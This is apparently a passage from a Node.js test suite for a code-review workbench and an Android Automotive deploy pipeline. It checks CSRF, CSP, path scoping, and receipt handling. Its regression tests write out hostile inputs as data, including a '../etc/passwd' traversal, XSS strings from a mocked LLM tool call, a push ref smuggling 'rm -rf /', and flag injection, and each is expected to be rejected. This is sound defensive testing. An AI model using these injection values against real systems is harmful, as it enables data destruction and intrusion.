      const flOk = await fetch(
        `${srv.url}/api/file-lines?mode=head&sha=${stData.liveHeadSha}&file=${encodeURIComponent(ctrlRel)}&start=2&end=5`,
        { headers }
      );
      assert.equal(flOk.status, 200);
      const flData = await flOk.json();
      assert.equal(flData.lines.length, 4);
      assert.equal(flData.lines[0].line, 2);

      // /api/file-lines blocks sensitive path & traversal & missing CSRF token
      const flSens = await fetch(`${srv.url}/api/file-lines?mode=wip&file=local.properties&start=1&end=5`, { headers });
      assert.equal(flSens.status, 403);
      const flTrav = await fetch(`${srv.url}/api/file-lines?mode=wip&file=../etc/passwd&start=1&end=5`, { headers });
      assert.equal(flTrav.status, 400);
      const flNoTok = await fetch(`${srv.url}/api/file-lines?mode=head&sha=${stData.liveHeadSha}&file=${encodeURIComponent(ctrlRel)}`);
      assert.equal(flNoTok.status, 403);

      // /api/file/reviewed persistence
      const rvRes = await fetch(`${srv.url}/api/file/reviewed`, {
        method: 'POST',
        headers: postHeaders,
        body: JSON.stringify({ mode: 'head', file: ctrlRel, reviewed: true }),
      });
      assert.equal(rvRes.status, 200);
      const stRes2 = await fetch(`${srv.url}/api/state?mode=head`, { headers });
      const stData2 = await stRes2.json();
      assert.equal(stData2.session.reviewedFiles[ctrlRel]?.reviewed, true);

      // Premise confirm/reject via resolveFinding on synthetic L2 finding
      const seededSession = (await import('../src/state.mjs')).loadSession(repo, stData.liveHeadSha);
      seededSession.findings.push(f);
      (await import('../src/state.mjs')).saveSession(repo, seededSession);
      const pc = resolveFinding(repo, stData.liveHeadSha, f.id, { action: 'premise_confirm' });
      assert.equal(pc.finding.premiseStatus, 'CONFIRMED');
      assert.equal(pc.finding.state, 'UNRESOLVED');
      const pr = resolveFinding(repo, stData.liveHeadSha, f.id, { action: 'premise_reject', reason: 'Runs on BgHandler' });
      assert.equal(pr.finding.premiseStatus, 'REJECTED');
      assert.equal(pr.finding.state, 'DISAGREE_RESOLVED');

      // UI HTML hygiene check (Set B Anthropic Warm Editorial — zero emojis, zero gradients, zero forbidden terms, zero external URLs)
      const uiHtml = fs.readFileSync(path.join(process.cwd(), 'ui', 'index.html'), 'utf8');
      assert.ok(uiHtml.includes('data-theme="anthropic"'), 'UI must default to Set-B Anthropic Warm Editorial theme');
      assert.ok(uiHtml.includes('<!--__CRITIQUE_BOOTSTRAP__-->'), 'UI must include bootstrap placeholder');
      assert.ok(!/linear-gradient|radial-gradient/i.test(uiHtml), 'UI must contain zero CSS gradients');
      assert.ok(!/https?:\/\//i.test(uiHtml), 'UI must contain zero external CDN URLs');
      assert.ok(!/Approved by Critique|已通过 Critique|Judge 已验证/.test(uiHtml), 'UI must contain zero forbidden phrases');
      assert.ok(!/[\u{1F300}-\u{1FAFF}]/u.test(uiHtml), 'UI must contain zero emojis');
      assert.ok(!/\bonclick\s*=/i.test(uiHtml), 'UI must contain zero inline onclick handlers (strict nonce CSP)');

      // Kiro P0-P2 security regressions:
      // 1) CSP script-src must use nonce and forbid 'unsafe-inline'
      const pageRes = await fetch(`${srv.url}/`);
      const csp = pageRes.headers.get('content-security-policy') || '';
      assert.ok(/script-src\s+'self'\s+'nonce-[A-Za-z0-9+/=]+'/.test(csp), `Expected strict nonce script-src CSP, got: ${csp}`);
      assert.ok(!/script-src[^;]*'unsafe-inline'/.test(csp), 'script-src must NEVER allow unsafe-inline');

      // 2) LLM malicious startLine string must be coerced to integer (prevents stored XSS)
      const xssL2 = await runLayer2Critic(snap, profile, {
        passes: 1,
        enableJudge: false,
        customCaller: async ({ step }) => {
          if (step === 0) {
            return JSON.stringify({
              tool_call: {
                name: 'read_file_lines',
                args: {
                  file: ctrlRel,
                  startLine: '1" autofocus onfocus="alert(1)',
                  endLine: '5" onmouseover="evil()',
                  extraEvil: '<script>x</script>',
                },
              },
            });
          }
          return JSON.stringify({
            findings: [
              {
                rule_id: 'M4',
                severity: 'P0_BLOCKER',
                file: ctrlRel,
                line: 5,
                evidence: 'Sync VHAL call on slider callback.',
                premise: 'Callback executes on MainLooper.',
              },
            ],
          });
        },
      });
      assert.equal(xssL2.findings.length, 1);
      const safeTraceArgs = xssL2.findings[0].detectiveTrace[0].args;
      assert.equal(typeof safeTraceArgs.startLine, 'number');
      assert.equal(safeTraceArgs.startLine, 1);
      assert.equal(typeof safeTraceArgs.endLine, 'number');
      assert.equal('extraEvil' in safeTraceArgs, false);

      // 3) premise_reject must reject empty reason AND reject findings without premise
      const noPremiseFinding = {
        ...xssL2.findings[0],
        id: 'L2:M4:nopremise',
        premise: null,
        premiseStatus: null,
      };
      const sesForPremise = (await import('../src/state.mjs')).loadSession(repo, stData.liveHeadSha);
      sesForPremise.findings.push(xssL2.findings[0], noPremiseFinding);
      (await import('../src/state.mjs')).saveSession(repo, sesForPremise);

      const emptyReasonRes = await fetch(`${srv.url}/api/finding/resolve`, {
        method: 'POST',
        headers: postHeaders,
        body: JSON.stringify({ mode: 'head', findingId: xssL2.findings[0].id, action: 'premise_reject', reason: '   ' }),
      });
      assert.equal(emptyReasonRes.status, 400, 'premise_reject without non-empty reason must fail with 400');

      const noPremiseRes = await fetch(`${srv.url}/api/finding/resolve`, {
        method: 'POST',
        headers: postHeaders,
        body: JSON.stringify({ mode: 'head', findingId: noPremiseFinding.id, action: 'premise_reject', reason: 'Trying bypass' }),
      });
      assert.equal(noPremiseRes.status, 400, 'premise_reject on finding without premise must fail with 400');

      // 4) /api/file-lines must reject out-of-session files (403)
      writeFile(repo, 'unrelated-untracked.txt', 'secret=123\n');
      const outScopeRes = await fetch(`${srv.url}/api/file-lines?mode=head&file=unrelated-untracked.txt&start=1&end=5`, { headers });
      assert.equal(outScopeRes.status, 403, '/api/file-lines must block files outside session scope');
    } finally {
      srv.server.close();
    }
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('3-Pillar gdevice + car-device-mcp + critique-workbench closed-loop deliver pipeline & pre-push gate', async () => {
  const { parseTrailingJson, resolveGdeviceBinary, runDeliverPipeline } = await import('../src/gdevice.mjs');

  // 1) parseTrailingJson handles Gradle preamble noise before structured JSON
  const noisy = '> Task :car-sysui:assembleDebug UP-TO-DATE\nBUILD SUCCESSFUL in 2s\n{\n  "ok": true,\n  "serial": "emu-1",\n  "strategy": "delta"\n}\n';
  const parsed = parseTrailingJson(noisy);
  assert.equal(parsed?.ok, true);
  assert.equal(parsed?.strategy, 'delta');

  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  const prevMcpHome = process.env.CAR_DEVICE_MCP_HOME;
  const mockHome = makeTmpDir('cw-deliver-home-');
  const mockMcpHome = makeTmpDir('cw-deliver-mcp-');
  process.env.CRITIQUE_WORKBENCH_HOME = mockHome;
  process.env.CAR_DEVICE_MCP_HOME = mockMcpHome;

  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    // Clean Kotlin commit (zero L1 blockers)
    writeFile(
      repo,
      'car-sysui/src_override/java/com/android/systemui/car/DockCleanController.kt',
      'package com.android.systemui.car\nclass DockCleanController {\n    fun ready(): Boolean = true\n}\n'
    );
    git(['add', '.'], repo);
    git(['commit', '-m', 'Clean dock controller for 3-pillar deliver test'], repo);
    const curSha = git(['rev-parse', 'HEAD'], repo);

    // Create a fake built APK outside git tracking (inside build/)
    const builtApk = path.join(repo, 'car-sysui/build/outputs/apk/debug/CarSystemUI.apk');
    fs.mkdirSync(path.dirname(builtApk), { recursive: true });
    fs.writeFileSync(builtApk, Buffer.from('PK\x03\x04mock-apk-payload'));
    const apkSha = 'a1b2c3d4e5f6'.repeat(5) + '1234';

    // Create mock tools/gdevice/bin/gdevice executable to test auto-discovery
    const mockGdeviceDir = makeTmpDir('cw-mock-gdevice-');
    const mockGdeviceBin = path.join(mockGdeviceDir, 'gdevice');
    fs.writeFileSync(
      mockGdeviceBin,
      `#!/usr/bin/env node
const args = process.argv.slice(2);
const sub = args[0];
if (process.env.MOCK_GDEVICE_FAIL === '1') {
  console.log(JSON.stringify({ ok: false, status: 'rolled-back', failureReason: 'Crash loop detected; auto-rolled back', crashSnippet: 'FATAL EXCEPTION: main' }));
  process.exit(1);
}
if (sub === 'status') {
  console.log(JSON.stringify({
    ok: true,
    device: { serial: 'aaos-emu-5556', model: 'Automotive_Ultrawide', product: 'sdk_car' },
    localApk: { path: 'car-sysui/build/outputs/apk/debug/CarSystemUI.apk', sizeBytes: 20, sha256: '${apkSha}' },
    targetPath: '/system_ext/priv-app/CarSystemUI/CarSystemUI.apk',
    upToDate: true
  }));
  process.exit(0);
}
console.log('> Task :car-sysui:assembleDebug UP-TO-DATE');
console.log(JSON.stringify({
  ok: true,
  serial: 'aaos-emu-5556',
  status: 'ok',
  targetPath: '/system_ext/priv-app/CarSystemUI/CarSystemUI.apk',
  strategy: 'delta',
  reusedPct: 99.6,
  pid: 4242,
  pssKb: 142000,
  pssDeltaKb: 120,
  totalMs: 1060
}));
`,
      { mode: 0o755 }
    );

    // Mock car-device-mcp executable that verifies --expect-apk & --serial were auto-wired from gdevice!
    const mockMcpBin = path.join(mockGdeviceDir, 'car-device-mcp.mjs');
    fs.writeFileSync(
      mockMcpBin,
      `#!/usr/bin/env node
import fs from 'node:fs';
import path from 'node:path';
const args = process.argv.slice(2);
const getFlag = (name) => { const idx = args.indexOf(name); return idx !== -1 ? args[idx + 1] : null; };
const repoArg = getFlag('--repo');
const serialArg = getFlag('--serial');
const expectApkArg = getFlag('--expect-apk');
if (serialArg !== 'aaos-emu-5556') {
  console.error('Expected auto-wired --serial aaos-emu-5556, got ' + serialArg);
  process.exit(2);
}
if (!expectApkArg || !expectApkArg.endsWith('CarSystemUI.apk')) {
  console.error('Expected auto-wired --expect-apk CarSystemUI.apk, got ' + expectApkArg);
  process.exit(3);
}
const evDir = path.join(process.env.CAR_DEVICE_MCP_HOME, 'evidence', 'deliver-run-1');
const shotPath = path.join(evDir, 'screenshots', 'disp-0.jpg');
fs.mkdirSync(path.dirname(shotPath), { recursive: true });
fs.writeFileSync(shotPath, Buffer.from([0xff, 0xd8, 0xff, 0xd9]));
const ev = {
  schemaVersion: '2.0',
  status: 'PASS',
  playbookId: 'driving-restriction-ux',
  passedSteps: 7,
  stepCount: 7,
  binding: {
    repoRoot: repoArg,
    commitSha: '${curSha}',
    workingTreeDirty: false,
    headChangedDuringRun: false,
    deviceArtifactMatched: true,
    bindingStatus: 'VERIFIED_BOUND',
  },
  device: { serial: serialArg, rendererTag: 'EMU_SWIFTSHADER', sysuiArtifact: { apkSha256: '${apkSha}' } },
  observerEffects: { tierBUsed: true, mirrorDisplays: ['car-mcp-mirror-0'] },
  screenshotManifest: [{ path: shotPath, bytes: 4, sha256: '0'.repeat(64) }],
  steps: [],
};
fs.writeFileSync(path.join(evDir, 'evidence.json'), JSON.stringify(ev, null, 2));
console.log(JSON.stringify({ status: 'PASS', passedSteps: 7, stepCount: 7, binding: ev.binding, jsonPath: path.join(evDir, 'evidence.json') }));
`,
      { mode: 0o755 }
    );

    // 2) Full 3-pillar deliver run (gdevice -> car-device-mcp auto --expect-apk -> critique check)
    // Add untracked apk dir to .gitignore? Keep repo clean by putting builtApk outside tracked tree via .git/info/exclude
    fs.appendFileSync(path.join(repo, '.git', 'info', 'exclude'), '\ncar-sysui/build/\n');

    const resDeliver = await runDeliverPipeline(repo, {
      gdeviceBin: mockGdeviceBin,
      mcpBin: mockMcpBin,
      tierB: true,
      allowTier2: true,
      skipLlm: true,
    });
    assert.equal(resDeliver.ok, true);
    assert.equal(resDeliver.stages.deploy.status, 'PASS');
    assert.equal(resDeliver.stages.deploy.serial, 'aaos-emu-5556');
    assert.equal(resDeliver.stages.deviceVerify.status, 'PASS');
    assert.equal(resDeliver.stages.deviceVerify.bindingStatus, 'VERIFIED_BOUND');
    assert.equal(resDeliver.stages.critique.status, 'PASS');
    assert.equal(resDeliver.stages.critique.dynamicEvidenceStatus, 'BOUND');
    assert.equal(resDeliver.stages.critique.deviceArtifactVerified, true);
    assert.equal(resDeliver.stages.critique.deployReceiptLinked, true);
    assert.ok(resDeliver.stages.critique.gerritSummary.includes('Device Deploy (gdevice): ok (delta, reused 99.6%, 1060ms, PSS 142000KB (+120KB)'));
    assert.ok(resDeliver.stages.critique.gerritSummary.includes('Device Dynamic Verify [BOUND · APK-VERIFIED]: PASS'));

    // 3) --push-ref on unsigned HEAD MUST be BLOCKED by pre-push gate!
    const resBlockedPush = await runDeliverPipeline(repo, {
      skipDeploy: true,
      skipDevice: true,
      skipLlm: true,
      pushRef: 'refs/for/main',
    });
    assert.equal(resBlockedPush.ok, false);
    assert.equal(resBlockedPush.stages.push.status, 'BLOCKED');

    // 4) Invalid --push-ref shell/injection attempt MUST be rejected
    const resBadRef = await runDeliverPipeline(repo, {
      skipDeploy: true,
      skipDevice: true,
      skipLlm: true,
      pushRef: 'refs/for/main;rm -rf /',
    });
    assert.equal(resBadRef.ok, false);
    assert.equal(resBadRef.stages.push.status, 'BLOCKED');

    // 5) gdevice auto-rollback failure MUST abort pipeline fail-closed AND clear any stale prior 'ok' receipt!
    process.env.MOCK_GDEVICE_FAIL = '1';
    try {
      const resFailDeploy = await runDeliverPipeline(repo, {
        gdeviceBin: mockGdeviceBin,
        mcpBin: mockMcpBin,
        skipLlm: true,
      });
      assert.equal(resFailDeploy.ok, false);
      assert.equal(resFailDeploy.stages.deploy.status, 'FAIL');
      assert.equal(resFailDeploy.stages.deviceVerify.status, 'SKIPPED');
      const { loadDeployReceipt } = await import('../src/state.mjs');
      assert.equal(loadDeployReceipt(repo, curSha), null, 'Failed redeploy must clear stale prior ok receipt');
    } finally {
      delete process.env.MOCK_GDEVICE_FAIL;
    }

    // 6) P1-1 regression: Dirty working tree MUST NOT save a HEAD deploy receipt!
    writeFile(repo, 'car-sysui/src_override/java/com/android/systemui/car/UncommittedTmp.kt', 'package com.android.systemui.car\nclass UncommittedTmp\n');
    const resDirtyDeliver = await runDeliverPipeline(repo, {
      gdeviceBin: mockGdeviceBin,
      mcpBin: mockMcpBin,
      skipDevice: true,
      skipLlm: true,
    });
    assert.equal(resDirtyDeliver.workingTreeDirty, true);
    assert.equal(resDirtyDeliver.stages.deploy.receiptSaved, false);
    assert.equal(resDirtyDeliver.stages.critique.deployReceiptLinked, false);
    fs.unlinkSync(path.join(repo, 'car-sysui/src_override/java/com/android/systemui/car/UncommittedTmp.kt'));

    // 7) P1-2 regression: Layer 1 failure MUST block --push-ref even on a non-protected branch (refs/heads/release-x)!
    writeFile(repo, 'car-sysui/src_override/java/com/android/systemui/car/BadBang.kt', 'package com.android.systemui.car\nclass BadBang { fun f(x: String?) = x!!.length }\n');
    git(['add', '.'], repo);
    git(['commit', '-m', 'Introduce L1 P0 !! violation'], repo);
    const resL1BlockPush = await runDeliverPipeline(repo, {
      skipDeploy: true,
      skipDevice: true,
      skipLlm: true,
      pushRef: 'refs/heads/release-x',
    });
    assert.equal(resL1BlockPush.ok, false);
    assert.equal(resL1BlockPush.stages.critique.layer1Passed, false);
    assert.equal(resL1BlockPush.stages.push.status, 'BLOCKED');

    // 8) P2-1 regression: Leading-dash serial/flow/remote flag injection MUST be rejected
    await assert.rejects(
      () => runDeliverPipeline(repo, { skipDeploy: true, mcpBin: mockMcpBin, serial: '--allow-tier2', skipLlm: true }),
      /Invalid ADB serial/
    );
    await assert.rejects(
      () => runDeliverPipeline(repo, { skipDeploy: true, mcpBin: mockMcpBin, flow: '--allow-tier2', skipLlm: true }),
      /Invalid flow target/
    );

    // 9) resolveGdeviceBinary finds explicit executable
    const resolved = resolveGdeviceBinary(repo, mockGdeviceBin);
    assert.equal(resolved.found, true);
    assert.equal(resolved.binPath, mockGdeviceBin);
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
    process.env.CAR_DEVICE_MCP_HOME = prevMcpHome || '';
  }
});
